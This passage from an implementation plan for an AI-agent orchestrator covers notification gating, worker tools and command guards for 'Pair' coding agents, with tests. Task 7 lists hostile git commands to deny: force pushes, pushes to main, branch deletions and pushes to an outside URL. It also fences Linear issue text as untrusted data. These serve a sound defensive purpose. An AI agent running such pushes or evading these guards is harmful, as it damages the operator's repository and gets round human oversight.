      with pytest.raises(sqlite3.IntegrityError): insert_item(conn, task="t1", decision="interrupt", key="k2")
  # tests/e2e/test_pair_config.py
  def test_pair_enabled_defaults_and_server_refusal(tmp_path):
      assert pair_enabled(laptop_config().settings) is True
      assert pair_enabled(server_config().settings) is False
      out = run_cli(["doctor"], config=server_config(pair={"enabled": True}))
      assert "pair.enabled: true is refused in server mode" in out.stderr
      assert laptop_config().settings.pair.max_rounds == 5
      write_artifact("pair_config", {...})
  def test_append_message_refuses_over_20kb(core):
      with pytest.raises(ValueError, match="20 KB"): append_message_tx(core, wf, sender="author",
          recipient="reviewer", kind="message", text="x" * (20 * 1024 + 1))
  ```
- [ ] **Step 2: Run them to see them fail.** Run `uv run pytest -q tests/test_migration_20.py tests/e2e/test_pair_config.py`. Expected: FAIL, with `schema_version == 19` and `AttributeError: 'Settings' object has no attribute 'pair'`.
- [ ] **Step 3: Implement** the migration, the settings, the registration and `pair/records.py` as above.
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_migrations.py tests/test_config.py tests/test_policy.py tests/e2e/test_m4s_tools.py` (still green: the inert defaults change no behaviour).
- [ ] **Step 5: Commit** `feat(switchboard): migration 20, pair settings and records (Pair Task 1)`.

### Task 2: The attention gate core

**Files:**
- Create:
  - `switchboard/src/switchboard/attention.py`
  - `switchboard/src/switchboard/attention_store.py`
- Test:
  - `switchboard/tests/test_attention_rules.py` (includes `test_every_emitted_kind_is_classified`)
  - `switchboard/tests/test_attention_store.py`
- Modify:
  - `HOW-IT-WORKS.md` (§5b)

**Interfaces:**
- **Produces, `attention.py`** (pure: no I/O, no clock):
  ```python
  BURST_SECONDS = 30
  INTERRUPT_KINDS: frozenset[str] = {
      "pair.plan_ready", "deliver.plan_approval", "plan_mode.ready", "budget.cap",
      "permission.asked", "decision.asked", "routine.escalated", "gate.grant",
      "gate.helper_proposal", "gate.linear_held", "pair.escalation", "agent.escalate",
      "deliver.stuck_repeat", "pr.ready", "review.ready", "task.stopped", "stall.second",
      "crash.second", "pr.merged", "prwatch.closed", "prwatch.needs_operator",
      "advice.change", "chat.reply"}
  UNREAD_KINDS: frozenset[str] = {
      "pair.peer_message", "pair.round", "pair.quiet", "run.turn_finished", "stall.first",
      "crash.first", "pair.account_moved", "pair.crash_resumed", "pair.scan_note",
      "capacity.waiting", "helper.result", "improve.finding",
      "improve.digest", "prwatch.update", "merge_next.drafted", "chat.relay"}
  SILENT_KINDS = frozenset({"pr.merged"})
  CLOSE_EXEMPT = frozenset({"pr.merged", "task.stopped", "pr.ready", "review.ready"})
  @dataclass(frozen=True) class Event:
      kind: str; key: str; task_id: str | None; at: datetime
      seeded: bool = False; blocking: bool = False; pr_state: str | None = None
  @dataclass(frozen=True) class TaskFacts:
      status: str | None; acknowledged_at: datetime | None
      focused: bool | None; last_push_at: datetime | None; open_interrupt_key: str | None
  @dataclass(frozen=True) class Interrupt: push: Literal["now", "hold", "none"]; silent: bool; replaces: str | None
  @dataclass(frozen=True) class Unread: pass
  @dataclass(frozen=True) class Drop: reason: str
  def decide(event: Event, task: TaskFacts | None, now: datetime) -> Interrupt | Unread | Drop
  def push_now(task: TaskFacts | None, now: datetime) -> Literal["now", "hold"]
  ```
  `decide`'s rules, first match wins:
  1. Task `done` or `cancelled` and the kind is not in `CLOSE_EXEMPT`: `Drop("closed")`.
  2. `pr.ready` with `pr_state` MERGED or CLOSED: `Drop("pr_ended")`.
  3. Seeded (replayed at startup; restored state is never news):
     - and blocking: `Interrupt(push="none")`;
     - otherwise: `Drop("seeded")`, for every kind.
  4. Blocking, or the kind is in `INTERRUPT_KINDS`, or the kind is unknown (logged): `Interrupt(push=push_now(task, now), silent=kind in SILENT_KINDS, replaces=task.open_interrupt_key if task else None)`. `task` is `None` for task-less kinds such as `chat.reply`.
  5. Otherwise: `Unread`.

  `push_now`:
  - `focused is True`: `"hold"`;
  - `last_push_at` within 30 s: `"hold"` (merged later);
  - otherwise `"now"`. Unknown presence (`None`) is `"now"`.
- **Produces, `attention_store.py`:**
  ```python
  @dataclass(frozen=True) class Item:
      id: str; task_id: str | None; kind: str; key: str; decision: str; blocking: bool
      seeded: bool; silent: bool; message_id: str | None; sent_at: str | None; closed_at: str | None
  def owner_task(core: Core, task_id: str | None) -> str | None     # a Pair reviewer child -> its Pair task
  def task_facts(core: Core, task_id: str | None, now: datetime, presence: "Presence") -> TaskFacts | None
  def record_tx(core: Core, event: Event, *, message_id: str | None = None) -> Item  # INSERT OR IGNORE by key; replaces the task's open interrupt
  def gate(core: Core, event: Event, *, message_id: str | None = None) -> Item       # record_tx in its own tx
  def item_for_message(core: Core, message_id: str) -> Item | None
  def mark_sent(core: Core, item_id: str, at: datetime) -> None
  def held(core: Core, task_id: str) -> list[Item]        # open interrupts not sent
  def acknowledge(core: Core, task_id: str, now: datetime) -> None  # acknowledged_at; closes Unread items <= now
  def unread_tasks(core: Core) -> set[str]
  def close_for_task_tx(core: Core, task_id: str, why: str) -> None
  class Presence:   # in memory, per daemon
      def focus(self, stream_id: str, task_id: str | None) -> list[str]   # returns tasks that lost focus
      def drop(self, stream_id: str) -> list[str]
      def focused(self, task_id: str) -> bool | None                       # None: no stream connected
  ```

- [ ] **Step 1: Write the failing tests.** The docstring of `test_attention_rules.py` lists the failure modes: a blocking item that never pushes; a closed task's item that still pushes; a merged PR still shown as Ready; a seeded item pushed; the burst window off by one; focus treated as permanent.
  ```python
  @pytest.mark.parametrize("kind,blocking,want", [*((k, False, Interrupt) for k in INTERRUPT_KINDS),
                                                  *((k, False, Unread) for k in UNREAD_KINDS)])
  def test_every_rule_in_the_table(kind, blocking, want): assert isinstance(decide(ev(kind), open_task(), T0), want)
  def test_blocking_events_are_never_unread_or_dropped():       # Review Focus 1
      for kind in UNREAD_KINDS | {"made.up"}:
          d = decide(ev(kind, blocking=True), open_task(focused=True), T0)
          assert isinstance(d, Interrupt) and d.push == "hold"
          d = decide(ev(kind, blocking=True, seeded=True), open_task(), T0)
          assert isinstance(d, Interrupt) and d.push == "none"
  def test_closed_task_drops_except_final_outcomes():
      assert decide(ev("pair.peer_message"), task(status="done"), T0) == Drop("closed")
      assert isinstance(decide(ev("pr.merged"), task(status="done"), T0), Interrupt)
  def test_ready_item_for_merged_pr_drops(): assert decide(ev("pr.ready", pr_state="MERGED"), open_task(), T0) == Drop("pr_ended")
  def test_burst_window_30s():
      assert push_now(open_task(last_push_at=T0), T0 + timedelta(seconds=29)) == "hold"
      assert push_now(open_task(last_push_at=T0), T0 + timedelta(seconds=30)) == "now"
  def test_unknown_presence_sends(): assert push_now(open_task(focused=None), T0) == "now"
  def test_silent_merged(): assert decide(ev("pr.merged"), open_task(), T0).silent is True
  def test_seeded_non_blocking_is_dropped_for_every_kind():
      for kind in INTERRUPT_KINDS | UNREAD_KINDS: assert decide(ev(kind, seeded=True), open_task(), T0) == Drop("seeded")
  def test_task_less_interrupt_has_no_replaces():
      d = decide(ev("chat.reply", task_id=None), None, T0); assert isinstance(d, Interrupt) and d.replaces is None
  def test_every_emitted_kind_is_classified():          # R9 guard: no task adds a kind without classifying it
      kinds = ast_literal_kinds(SRC, calls={"Event", "record_tx", "gate"}); assert kinds <= INTERRUPT_KINDS | UNREAD_KINDS
  # tests/test_attention_store.py (real Core on a tmp DB)
  def test_one_item_per_task_newer_interrupt_replaces(core):
      a = gate(core, ev("decision.asked", key="q:1", task_id=t)); b = gate(core, ev("pr.ready", key="pr:1", task_id=t))
      assert get(core, a.id).replaced_by == b.id and open_interrupts(core, t) == [b.id]
  def test_same_key_twice_is_one_item(core): assert gate(core, e).id == gate(core, e).id
  def test_viewing_acknowledges(core):
      gate(core, ev("pair.round", task_id=t)); acknowledge(core, t, T1); assert t not in unread_tasks(core)
  def test_reviewer_child_maps_to_pair_task(core): assert owner_task(core, child) == pair_task
  ```
- [ ] **Step 2: Run them to see them fail.** Run `uv run pytest -q tests/test_attention_rules.py tests/test_attention_store.py`. Expected: FAIL with `ModuleNotFoundError: switchboard.attention`.
- [ ] **Step 3: Implement** both modules with the signatures above.
- [ ] **Step 4: Run them to pass.** Then run `uv run ruff check .`.
- [ ] **Step 5: Commit** `feat(switchboard): the attention gate core (Pair Task 2)`.

### Task 3: Telegram through the gate: one `post`, burst merge, focus hold, silent merge notice

**Files:**
- Modify:
  - `switchboard/src/switchboard/channels/telegram.py`
  - `switchboard/src/switchboard/channels/telegram_api.py`
  - `switchboard/src/switchboard/prwatch/notices.py`
  - `switchboard/src/switchboard/attention_store.py` (`event_for_question`)
  - `switchboard/src/switchboard/app.py` (`post_watch_notice`, `Presence` construction, blur flush, mount `attention_api`)
  - `switchboard/src/switchboard/web/stream.py` (first frame `hello`; `Presence.drop` on close)
  - `HOW-IT-WORKS.md` (§5b)
- Create:
  - `switchboard/src/switchboard/web/attention_api.py` (`POST /api/focus`; Task 5 adds `ack`)
- Test:
  - `switchboard/tests/test_telegram_gate_guard.py`
  - `switchboard/tests/e2e/test_attention_telegram.py`
  - artifact `attention_telegram.e2e.json`

**Interfaces:**
- **Consumes:** `attention_store.gate`, `record_tx`, `item_for_message`, `held`, `mark_sent`, `Presence`, `attention.push_now`.
- **Produces:**
  ```python
  # TelegramChannel
  def post(self, text: str, *, item: Item, buttons: Buttons | None = None,
           message_id: str | None = None, reply_to: int | None = None) -> None
      # item is keyword-only and required; Drop/Unread items are never queued; push "hold" parks the text
      # per task and re-checks on a 30 s timer (one merged message: texts joined by "\n\n",
      # buttons of the newest); Interrupt(push="none") is never queued.
  def _enqueue(self, out: Outgoing) -> None          # the only writer of self._outbox
  def flush_held(self, task_id: str) -> None         # called by app on Presence blur
  async def send_to_user(self, text: str, kind: str | None = None, *, wake: str | None = None) -> None
      # wake == "user_message" -> event "chat.reply", else "chat.relay"
  Outgoing.silent: bool = False                      # -> disable_notification=True
  # telegram_api.TelegramApi.send_message(..., disable_notification: bool = False)
  # prwatch.notices.Poster = Callable[[str, list[Button]], None] unchanged; notify_once_tx and
  #   record_notice_tx now call attention_store.record_tx(core, Event(kind, ...), message_id=...)
  #   (merged -> "pr.merged", closed -> "prwatch.closed", parked past deadline -> "prwatch.needs_operator",
  #    other keys -> "prwatch.update")
  def event_for_question(core: Core, q: Question) -> Event   # attention_store: blocking=True for every pending question
  # web/stream.py: first frame `event: hello\ndata: {"stream_id": "<id>"}`; Presence.drop(stream_id) on close
  #   (the dropped tasks go to flush_held)
  # web/attention_api.py: POST /api/focus  {"stream_id": str, "task_id": str | null} -> 204   # Presence.focus(...)
  ```
  Task 3 owns `Presence` on `app.py`, the stream frame and the focus route, so `w.open_stream` and `w.close_stream` work in this task. Task 5 only adds `ack` to `attention_api.py`.
- **Listener mapping** (inside `telegram.py`):

  | Listener kind | Event |
  |---|---|
  | `capacity_out` | `capacity.waiting` |
  | `grant_proposed` | `gate.grant` |
  | `helper_proposed` | `gate.helper_proposal` |
  | `approval_always` | `chat.reply` |
  | `question`, `workflow_question`, `question_escalated` | `event_for_question` |
  | `post_recorded(message_id)` | `item_for_message(message_id)`; no item: Interrupt, logged (R9) |

  `resend_undelivered` re-sends only interrupt items with `sent_at IS NULL` that are not seeded (R8).

- [ ] **Step 1: Write the failing tests.**
  ```python
  # tests/test_telegram_gate_guard.py (failure modes: a new caller posts around the gate; a post
  # without an item; a direct outbox write)
  def test_post_requires_an_item():
      sig = inspect.signature(TelegramChannel.post)
      assert sig.parameters["item"].kind is KEYWORD_ONLY and sig.parameters["item"].default is _empty
  def test_no_notify_path_bypasses_the_gate():
      calls = ast_calls(SRC, attrs={"_outbox", "_enqueue", "send_message"})
      assert {c.where for c in calls} <= {"TelegramChannel._enqueue", "TelegramChannel._send",
                                          "TelegramChannel.post", "TelegramChannel.listener:collapse"}
      for fn in ast_functions_calling(SRC, "_record_message_tx", first_arg="core_to_user"):
          assert calls_any(fn, {"record_tx", "gate"}), fn.where
  # tests/e2e/test_attention_telegram.py (M4RWorld + telegram fake)
  def test_burst_merges_within_30s(w):  # two interrupts for one task 10 s apart -> 1 message, then
      assert len(w.telegram_texts()) == 1; w.tick(seconds=30); assert "\n\n" in w.telegram_texts()[-1]
  def test_focus_holds_then_pushes_when_the_stream_closes(w):   # Review Focus 1
      sid = w.open_stream(focus=task); raise_gate(w, task); assert w.telegram_texts() == []
      w.close_stream(sid); w.settle(); assert len(w.telegram_texts()) == 1
  def test_restart_sends_no_seeded_and_resends_unsent_once(w):
      w.restart(); assert new_texts(w) == []        # nothing replayed
      unsent = gate_without_send(w); w.restart(); assert new_texts(w) == [unsent.text]
  def test_merged_notice_is_silent(w): assert w.telegram_sent[-1]["disable_notification"] is True
  def test_drop_and_unread_never_reach_telegram(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: `KeyError: 'item'` for the signature, and failed message counts (two messages sent, no hold).
- [ ] **Step 3: Implement.**
  - Rename the internal queue writer to `_enqueue`.
  - Route every existing sender through `post(item=...)`.
  - Add the held map and the 30 s timer: `loop.call_later(BURST_SECONDS - elapsed, ...)`.
  - On blur, `app.py` calls `telegram.flush_held(task_id)` for each task `Presence.focus()` or `drop()` returns.
- [ ] **Step 4: Run them to pass.** Run every Telegram suite: `uv run pytest -q tests/e2e -k "telegram or rp_ or chat_approvals or p2_"`. Rewrite artifacts only where a send moved from Telegram to the web on purpose, and list each in the report.
- [ ] **Step 5: Commit** `feat(switchboard): every Telegram send passes the attention gate (Pair Task 3)`.

### Task 4: Other notify paths and noise fixes 7, 8, 9, 10, 11

**Files:**
- Modify:
  - `switchboard/src/switchboard/orchestrator/agent.py` (relay events; skip the wake for a turn the operator started)
  - `switchboard/src/switchboard/orchestrator/prompt.py` (answer product-capability questions)
  - `switchboard/src/switchboard/app.py` (`send_to_user` passes the wake kind)
  - `switchboard/src/switchboard/core/runs.py` (`send(... source=...)` records `run.turn_source`)
  - `switchboard/src/switchboard/core/stalls.py` and `workflow/engine.py:2195` and `core/runs.py:2758` (first stall recorded on the web as `stall.first`)
  - `switchboard/src/switchboard/config.py` (`HeartbeatSettings.notify_first_stall` default `False`)
  - `switchboard/src/switchboard/improve/proposals.py` (`weekly_digest`)
  - `switchboard/src/switchboard/jobs/cache_ttl_job.py`
  - `switchboard/src/switchboard/channels/render.py` (`_routine_parts`; failure `error_kind` words at `:289`)
  - `switchboard/README.md` (`heartbeat.notify_first_stall` default is now `false`)
  - `HOW-IT-WORKS.md` (§5b)
- Test:
  - `switchboard/tests/e2e/test_attention_callers.py`
  - artifact `attention_callers.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  # orchestrator/agent.py
  def started_by_operator(core: Core, run_id: str) -> bool   # newest run.turn_source since the last idle == "operator"
  # _describe("run_idle") returns None when started_by_operator(...)
  # improve/proposals.py
  def weekly_digest(core: Core) -> str | None   # counts findings with state 'new' AND created_at > last digest's
                                                # time (kv DIGEST_KEY + previous week); None when 0; "minutes"
                                                # clause only when > 0; recorded as event "improve.digest"
  # jobs/cache_ttl_job.py: run(...) notifies only when cache_ttl.recommend(report)[0] is True,
  #   as event "advice.change"
  # render.py
  ERROR_WORDS = {"cycle_cap": "hit its correction limit", "blockers": "the builder is blocked",
                 "stuck_repeat": "is stuck on the same issue", "run_stopped": "stopped", "crash": "stopped after an error"}
  ```
  - Escalated routine question: headline `<orchestrator note>`, then `Question: …` behind the link, without the word "Routine".
  - Relay: `orchestrator.agent` passes `wake=event.kind` to `send_to_user`. A non-user wake is `chat.relay` (Unread, web only; R16).
  - First stall: `stalls.notice` rows are channel `web` with event `stall.first`.

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_operator_message_to_a_run_wakes_no_echo(w):        # fix 8
      run = manual_run(w); w.api("POST", f"/api/runs/{run}/send", {"text": "ok whats next?"})
      w.fake("claude").finish(run); w.settle(); assert w.brain.prompts() == []
      other = manual_run(w); w.fake("claude").finish(other); w.settle(); assert len(w.brain.prompts()) == 1   # positive control: a non-operator idle still wakes
  def test_first_stall_is_web_only_second_interrupts(w):      # fix 9
      stall_twice(w); assert [t for t in w.telegram_texts() if "stalled" in t] == [SECOND_STALL_TEXT]
  def test_digest_counts_only_new_since_last(w):              # fix 10
      seed_findings(w, n=9, at=WEEK1); run_digest(w, at=WEEK1); run_digest(w, at=WEEK2)
      assert digest_texts(w) == ["This week: 9 new improvement ideas (est. $… saved a week). Open Improve to choose."]
      assert "0 minutes" not in digest_texts(w)[0]
  def test_cache_ttl_keep_sends_nothing_change_sends_one(w):   # fix 11
      run_cache_ttl(w, recommend=(False, "keep 5m")); assert notices(w) == []
      run_cache_ttl(w, recommend=(True, "use 1h")); assert [n["kind"] for n in notices(w)] == ["advice.change"]   # positive control
  def test_escalated_routine_headline_is_the_note(w):         # fix 7
      text = escalate_routine(w, note="Core cannot run pnpm here; waive it or add it."); 
      assert text.splitlines()[0].startswith("Core cannot run pnpm") and "Routine question" not in text
  def test_relay_from_a_non_user_wake_is_web_only(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: a brain prompt recorded, two stall texts, `9 new` then `9 new` again, a cache note posted, and the `Routine question:` headline.
- [ ] **Step 3: Implement** the changes listed above.
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e -k "m4r_hang or m4s_relay or p5a or p1_cache_ttl or rp_"`. Rewrite the stall and digest artifacts on purpose and name them in the report.
- [ ] **Step 5: Commit** `fix(switchboard): quiet relays, first stalls, digest and cache-TTL notes; plain escalations (Pair Task 4)`.

### Task 5: Inbox, Home and acknowledgment through the gate (noise fixes 5, 6)

**Files:**
- Modify:
  - `switchboard/src/switchboard/inbox.py`
  - `switchboard/src/switchboard/web/home_api.py`
  - `switchboard/src/switchboard/web/workflow_api.py`
  - `switchboard/src/switchboard/web/attention_api.py` (Task 3 creates it with `POST /api/focus`; add `ack`, fenced)
  - `HOW-IT-WORKS.md` (§5b)
- Test:
  - `switchboard/tests/e2e/test_attention_inbox.py`
  - artifact `attention_inbox.e2e.json`

**Interfaces:**
- **Consumes:** `attention.decide`, `attention_store.task_facts`, `acknowledge`, `unread_tasks`, `Presence` (Task 2), `event_for_question` (Task 3). The `Presence` instance on `app.py`, the stream `hello` frame and `POST /api/focus` are Task 3's; Task 5's tests pass an empty `Presence()`.
- **Produces:**
  ```python
  # inbox.py
  def event_of(item: InboxItem, core: Core) -> Event       # question items: call attention_store.event_for_question (one mapping, F19);
                                                           # only the non-question Inbox kinds are mapped here; blocking for approval/stuck
  def _all(core, now, *, needs_only=False) -> list[InboxItem]  # Drop removed; Unread removed (dot instead);
                                                               # newest Interrupt kept per task_id
  # web/workflow_api.delivered(): skips tasks done/cancelled and workflows whose pr_watch stopped merged|closed
  # web/attention_api.py
  POST /api/tasks/{task_id}/ack -> {"acknowledged_at": str}    # acknowledge(); clears Plan ready (fix 6)
  # web/home_api: HomeOut.needs_you only Interrupt items; HomeOut.moving rows gain
  #   phase: str | None, round: int | None, age_seconds: int; task rows gain unread: bool
  #   (Task 5 owns this backend; Task 17 only consumes it)
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_ready_item_drops_when_pr_merged(w):                                                          # fix 5
      deliver_to_pr(w); assert ready_keys(w) == [pr_key(w)]; merge(w); assert ready_keys(w) == []   # positive control first
  def test_plan_ready_clears_on_view_and_stays_cleared(w):                                              # fix 6
      plan_ready(w); w.api("POST", f"/api/tasks/{t}/ack"); chat_with_run(w); assert "finished:" not in keys(w)
  def test_one_item_per_task_on_home(w): two_questions_same_task(w); assert len(home(w)["needs_you"]) == 1
  def test_unread_shows_as_dot_not_card(w):
      pair_round_event(w); assert home(w)["needs_you"] == [] and task_row(w)["unread"] is True
      w.api("POST", f"/api/tasks/{t}/ack"); assert task_row(w)["unread"] is False
  def test_closed_task_items_drop(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: the merged PR still listed, `finished:` back after the chat, two cards, and no `unread` key.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_rp_inbox.py tests/e2e/test_p2e_home.py`.
- [ ] **Step 5: Commit** `feat(switchboard): Inbox and Home through the attention gate; view acknowledges (Pair Task 5)`.

### Task 6: Pair worker tools (`send_to_peer`, `verdict`, `done`, `linear_read`, `linear_comment`)

**Files:**
- Modify:
  - `switchboard/src/switchboard/runtimes/worker_tools.py`
  - `switchboard/src/switchboard/runtimes/base.py` (fills in the inert Task 1 fields; fenced)
  - `switchboard/src/switchboard/runtimes/claude.py`
  - `switchboard/src/switchboard/runtimes/codex.py`
  - `switchboard/src/switchboard/runtimes/policy.py` (a fenced body branch only; the `pair_tools` parameter exists from Task 1)
  - `switchboard/src/switchboard/runtimes/fake.py`
  - `switchboard/src/switchboard/core/runs.py`
  - `switchboard/src/switchboard/security/rule_of_two.py` (`WORKER_DYNAMIC_TOOLS`)
  - `HOW-IT-WORKS.md` (§3a)
- Create:
  - `switchboard/src/switchboard/workflow/pair/linear_tools.py`
- Test:
  - `switchboard/tests/e2e/test_pair_tools.py`
  - artifact `pair_tools.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  # worker_tools.py
  PEER_TOOL, VERDICT_TOOL, DONE_TOOL = "send_to_peer", "verdict", "done"
  LINEAR_READ_TOOL, LINEAR_COMMENT_TOOL = "linear_read", "linear_comment"
  AUTHOR_TOOLS = (PEER_TOOL, VERDICT_TOOL, DONE_TOOL, LINEAR_READ_TOOL, LINEAR_COMMENT_TOOL)
  REVIEWER_TOOLS = (PEER_TOOL, VERDICT_TOOL)
  AUTHOR_VERDICTS = ("ready_for_review", "agree", "escalate"); REVIEWER_VERDICTS = ("approve", "changes", "escalate")  # R21
  PAIR_TOOL_IDS = frozenset(f"mcp__{SERVER}__{t}" for t in AUTHOR_TOOLS)
  def pair_body(name: str, role: str, args: Any) -> dict[str, Any]   # ValueError: unknown tool for role,
      # verdict kind not in the role's list, text > 20 KB, done.pr_url not a https://github.com/<o>/<r>/pull/<n>
  PairCall = Callable[[str, dict[str, Any]], Awaitable[str]]          # (name, body) -> text for the agent
  def build_worker_server(ask: Ask | None, request: Request | None = None,
                          pair: PairCall | None = None, pair_tools: tuple[str, ...] = ()) -> McpSdkServerConfig
  def codex_pair_tools(role: str) -> list[dict[str, Any]]            # DynamicToolSpec per REVIEWER_TOOLS
  # base.py: RunSpec.pair_role, RunSpec.pair and async RuntimeCallbacks.pair_tool(run_id, name, body) -> str
  #   exist from Task 1 (inert); Task 6 fills them in: the Claude and Codex runtimes await callbacks.pair_tool
  # core/runs.py
  class PairHandler(Protocol):
      async def handle_tool(self, run_id: str, name: str, body: dict[str, Any]) -> str: ...
      async def on_idle(self, run_id: str) -> bool: ...                 # True: Pair handled the idle
      async def on_failed(self, run: Run, error_kind: str, detail: str) -> bool: ...
      async def on_stall(self, run: Run, verdict: Any) -> bool: ...
  RunManager.pair: PairHandler | None = None
  async def RunManager.pair_tool(self, run_id: str, name: str, body: dict[str, Any]) -> str
      # linear_* -> linear_tools.handle; else self.pair.handle_tool; RunClosed -> worker_tools.STOPPED
  # _spec: pair_role from pair_state (author_run_id / reviewer_run_id); author: helper_tool=True; and it builds
  #   RunSpec.pair (PairContext: task id, repo slug, default branch, current pr_number from pair_state, cwd,
  #   scratch) at run start. Each phase starts fresh runs (R14), so pr_number is current
  # workflow/pair/linear_tools.py
  async def handle(core: Core, config: Config, run: Run, name: str, body: dict) -> str
      # read: LinearClient.issue(ref) fenced "linear_issue_untrusted"; comment: LinearOutbox op kind "comment"
  # policy.decide: the `pair_tools` parameter exists from Task 1; Task 6 adds a fenced branch that allows an id
  #   in PAIR_TOOL_IDS only when served
  # fake.FakeRuntime.call_pair_tool(run_id, name, args) -> str
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_author_server_lists_exactly_its_tools(w):             # M4SWorld capture
      opts = w.claude_client(author_run).options
      assert tool_names(opts.mcp_servers["switchboard_worker"]) == {"send_to_peer", "verdict", "done",
                                        "request_agent", "linear_read", "linear_comment"}
  def test_codex_reviewer_registers_peer_and_verdict_only(w):
      assert dynamic_tool_names(w, reviewer_thread) == ["send_to_peer", "verdict"]
  def test_reviewer_cannot_call_done_or_author_verdicts(w):
      assert "invalid" in call(w, reviewer, "done", {"pr_url": PR})
      assert "invalid" in call(w, reviewer, "verdict", {"kind": "agree", "text": ""})
  def test_message_over_20kb_is_refused_not_cut(w):
      out = call(w, author, "send_to_peer", {"text": "x" * (20 * 1024 + 1)}); assert "20 KB" in out
  def test_repo_server_named_like_ours_is_never_auto_allowed(w): ...
  def test_linear_read_is_core_run_and_fenced(w): assert "<<<DATA linear_issue_untrusted" in call(w, author, "linear_read", {"ref": "ENG-1"})
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: `KeyError: 'switchboard_worker'` or a missing tool.
Task 6 runs before the Pair kind exists, so its scenarios start the real runtimes with a hand-built `RunSpec(pair_role=...)` (the field exists from Task 1). `_spec` sets `pair_role` and `pair` from `pair_state` here too, and Task 9's scenarios exercise that path.

- [ ] **Step 3: Implement.** Mirror the `request_agent` plumbing at `claude.py:432` and the `codex.py:963` dynamic-tool registration and dispatch (`:1354`).
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_p2c_tool.py tests/e2e/test_m4s_mcp.py tests/test_rule_of_two.py`.
- [ ] **Step 5: Commit** `feat(switchboard): Pair worker tools on the worker server and Codex (Pair Task 6)`.

### Task 7: The Pair author's guards: push, gh, scan, scratch (noise fix 4)

**Files:**
- Create:
  - `switchboard/src/switchboard/runtimes/pair_guard.py`
- Modify:
  - `switchboard/src/switchboard/runtimes/approval_kind.py`
  - `switchboard/src/switchboard/runtimes/policy.py` (fenced body branches only; the `pair`, `scratch` parameters exist from Task 1)
  - `switchboard/src/switchboard/runtimes/claude.py`
  - `switchboard/src/switchboard/runtimes/base.py` (use of `scratch_dirs` and `pair_push_scan`; fenced, the fields exist from Task 1)
  - `switchboard/src/switchboard/core/workspace_env.py`
  - `switchboard/src/switchboard/core/runs.py` (`pair_push_scan`)
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/pair_harness.py` (`PairGuardWorld`, built on `M4SWorld`)
  - `switchboard/tests/e2e/test_pair_guards.py`
  - artifact `pair_guards.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  # approval_kind.py
  def split_commands(command: Any) -> list[list[str]] | None   # words per segment after _lex/_segments,
      # wrappers (env, timeout, nice, nohup, time, command, stdbuf) and `cd` segments kept;
      # None when an expansion, subshell, heredoc or `sh -c` makes the command unreadable
  # pair_guard.py
  from switchboard.runtimes.pair_context import PairContext   # defined in Task 1; do not redefine it here
  @dataclass(frozen=True) class GuardResult:
      verdict: Literal["allow", "deny", "not_mine"]; reason: str; push: bool = False
  def check_command(command: str, ctx: PairContext) -> GuardResult
      # unreadable and mentions git/gh -> deny; any segment git push -> check_git_push; gh -> check_gh
  def check_git_push(args: list[str], ctx: PairContext) -> GuardResult
  def check_gh(args: list[str], ctx: PairContext) -> GuardResult
  # workspace_env.py
  def scratch_dirs(cwd: Path, config_dir: Path, session_id: str | None, tmpdir: Path) -> tuple[Path, ...]
      # <cwd>/.switchboard, the run's TMPDIR, <config_dir>/projects/<encoded cwd>/<session_id>,
      # <tmpdir>/claude-<uid>/<encoded cwd>/<session_id>
  # policy.py
  # signatures exist from Task 1 (is_auto_allowed(..., *, scratch=()), decide(..., pair=None, scratch=())):
  #   Task 7 adds only fenced body branches, never a signature change
  def can_use_tool(...) -> PermissionResult    # a result object with .behavior and .message
  DENY_PAIR_OUTSIDE = "outside the worktree and the run's scratch dir: denied for Pair agents"
  DENY_PAIR_ASK = "Pair agents never ask the operator: send_to_peer, or verdict(escalate)"
  # core/runs.py
  async def RunManager.pair_push_scan(self, run_id: str) -> str | None   # deny reason "<file>:<line> …"
      # merge-base(origin/<default>, HEAD) .. HEAD via exfil_scan.scan_candidate in a thread;
      # non-secret findings -> event "pair.scan_note"
  ```
- **Rules:**
  - `git -C <dir>`, `--git-dir` and `--work-tree` are allowed only when they resolve inside `ctx.cwd`. Any `-c` or `--config-env` before `push` is denied.
  - **Remote:** it must be the literal `origin`. A URL, any other remote name, or a missing remote is denied (R17).
  - **Refspec:** `src[:dst]`; dst defaults to src only when src is a branch name. `HEAD` without dst is denied. The dst, normalised to `refs/heads/…`, must start with `refs/heads/sb/<task-id>-`.
  - **Forbidden flags:** `-f`, `--force`, `--force-with-lease`, `--force-if-includes`, `+` refspec, `--mirror`, `--all`, `--tags`, `--delete`, `-d`, and an empty-source `:dst` delete.
  - **gh is allowed for:**
    - `pr create`, `edit` and `ready` (own branch only: `--head` absent or `sb/<task-id>-*`; a number must equal `ctx.pr_number`);
    - `pr view`, `checks`, `comment`, `diff` and `list`;
    - `issue view`, `list` and `comment`;
    - `run view` and `list`;
    - `repo view`;
    - `api` GET (no `-X`, `--method`, `-f`, `-F`, `--field`, `--raw-field` or `--input`, or `-X GET`), and `api -X POST repos/<slug>/issues/<n>/comments`.
  - **gh is denied:** everything else.
  - `-R`/`--repo` must equal `ctx.repo_slug`.
  - Pair author Bash: guard deny → deny; otherwise sandboxed → allow; unsandboxed → deny.
  - An allowed push goes through `callbacks.pair_push_scan` (in `claude.py`'s permission callback) before the allow.

- [ ] **Step 1: Write the failing tests.**
  ```python
  HOSTILE = ["git push origin main", "cd x && git push origin main", "git -C . push origin HEAD:main",
             "env git push origin sb/t_x-a:main", "sh -c 'git push origin main'", "git push origin :sb/t_x-a",
             "git push --force origin sb/t_x-a", "git push --force-with-lease origin sb/t_x-a",
             "git push origin +sb/t_x-a", "git push --mirror origin", "git push --tags origin",
             "git push --delete origin sb/t_x-a", "git push https://github.com/o/r sb/t_x-a",
